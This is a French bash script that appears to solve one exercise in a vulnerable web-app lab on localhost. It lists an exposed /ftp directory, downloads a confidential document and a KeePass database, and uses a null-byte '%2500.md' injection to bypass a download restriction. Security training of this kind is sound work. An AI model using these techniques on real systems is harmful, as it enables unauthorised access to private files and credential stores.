#!/bin/bash
# 07 — fichiers sensibles exposés par le répertoire /ftp.
set -uo pipefail
B=http://127.0.0.1:3000

echo "=== Indice dans robots.txt ==="
curl -s "$B/robots.txt" | sed 's/^/  /'

echo
echo "=== Liste du répertoire ==="
curl -s "$B/ftp/" | grep -oE 'href="[^"]+"' | sed 's/href=//; s/"//g; s/^/  /'

echo
echo "=== Téléchargement des fichiers sensibles ==="
for f in acquisitions.md incident-support.kdbx; do
    printf '  %-24s ' "$f"
    curl -s -o "/tmp/$f" -w 'HTTP %{http_code} · %{size_download} octets\n' "$B/ftp/$f"
done
printf '  %-24s HTTP %s (corps d’erreur non conservé)\n' package.json.bak \
    "$(curl -s -o /dev/null -w '%{http_code}' "$B/ftp/package.json.bak")"

echo
echo "=== Document confidentiel ==="
head -5 /tmp/acquisitions.md | sed 's/^/  /'

echo
echo "=== Base KeePass ==="
SIG=$(head -c 8 /tmp/incident-support.kdbx | od -An -tx1 | tr -d ' \n')
printf '  signature : %s\n' "$SIG"
[ "${SIG:0:8}" = "03d9a29a" ] && printf '  type      : Keepass 2.x (KDBX)\n' \
                              || printf '  type      : inconnu\n'

echo
echo "=== Contournement de l’interdiction sur package.json.bak ==="
printf '  accès direct          : HTTP %s\n' \
    "$(curl -s -o /dev/null -w '%{http_code}' "$B/ftp/package.json.bak")"
printf '  octet nul (%s) : HTTP %s\n' '%2500.md' \
    "$(curl -s -o /tmp/pkgbak -w '%{http_code}' "$B/ftp/package.json.bak%2500.md")"
jq -r '"  nom : \(.name)", "  version : \(.version)"' /tmp/pkgbak

rm -f /tmp/acquisitions.md /tmp/incident-support.kdbx /tmp/package.json.bak /tmp/pkgbak
